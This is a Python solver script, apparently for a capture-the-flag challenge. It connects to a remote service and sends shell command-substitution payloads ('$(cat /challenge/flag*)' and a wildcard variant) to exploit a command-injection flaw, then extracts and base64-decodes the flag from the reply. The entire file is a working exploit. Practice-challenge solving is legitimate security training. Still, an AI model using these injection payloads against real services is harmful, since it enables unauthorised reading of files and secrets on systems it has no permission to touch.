import base64
import os
import re
import socket
import sys
import time

DEFAULT_HOST = "chal.tuctf.com"
DEFAULT_PORT = 30007
FLAG_RE = re.compile(r"[A-Za-z0-9_]+\{[^}\r\n]+\}")


def endpoint():
    host = os.environ.get("CTF_HOST")
    port = os.environ.get("CTF_PORT")
    if host and port:
        return host, int(port)
    root = os.environ.get("CTF_CHALLENGE_DIR")
    if root:
        for name in ("README.md", "challenge/README.md"):
            try:
                with open(os.path.join(root, name), "r", errors="replace") as handle:
                    text = handle.read()
            except OSError:
                continue
            match = re.search(r"\bnc\s+([A-Za-z0-9.-]+)\s+(\d+)", text)
            if match:
                return match.group(1), int(match.group(2))
    return host or DEFAULT_HOST, int(port or DEFAULT_PORT)


def connect(host, port, attempts=15):
    delay = 0.5
    last = None
    for _ in range(attempts):
        try:
            return socket.create_connection((host, port), timeout=8.0)
        except OSError as exc:
            last = exc
            time.sleep(delay)
            delay = min(delay * 2.0, 8.0)
    raise last


def read_prompt(sock, timeout=6.0):
    sock.settimeout(timeout)
    data = b""
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
        if data.rstrip().endswith(b">"):
            break
    return data


def extract_flag(blob):
    text = blob.decode("utf-8", "replace")
    for token in re.findall(r"[A-Za-z0-9+/]{8,}={0,2}", text):
        try:
            decoded = base64.b64decode(token + "=" * (-len(token) % 4)).decode("utf-8", "replace")
        except Exception:
            continue
        match = FLAG_RE.search(decoded)
        if match:
            return match.group(0)
    match = FLAG_RE.search(text)
    if match:
        return match.group(0)
    return None


def main():
    host, port = endpoint()
    commands = ["$(cat /challenge/flag*)", "$(cat /challenge/* 2>/dev/null)"]
    for command in commands:
        try:
            sock = connect(host, port)
        except OSError as exc:
            sys.stderr.write("connect failed: %s\n" % exc)
            return 1
        try:
            read_prompt(sock)
            sock.sendall(command.encode() + b"\n")
            reply = read_prompt(sock)
        finally:
            sock.close()
        flag = extract_flag(reply)
        if flag:
            print(flag)
            return 0
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
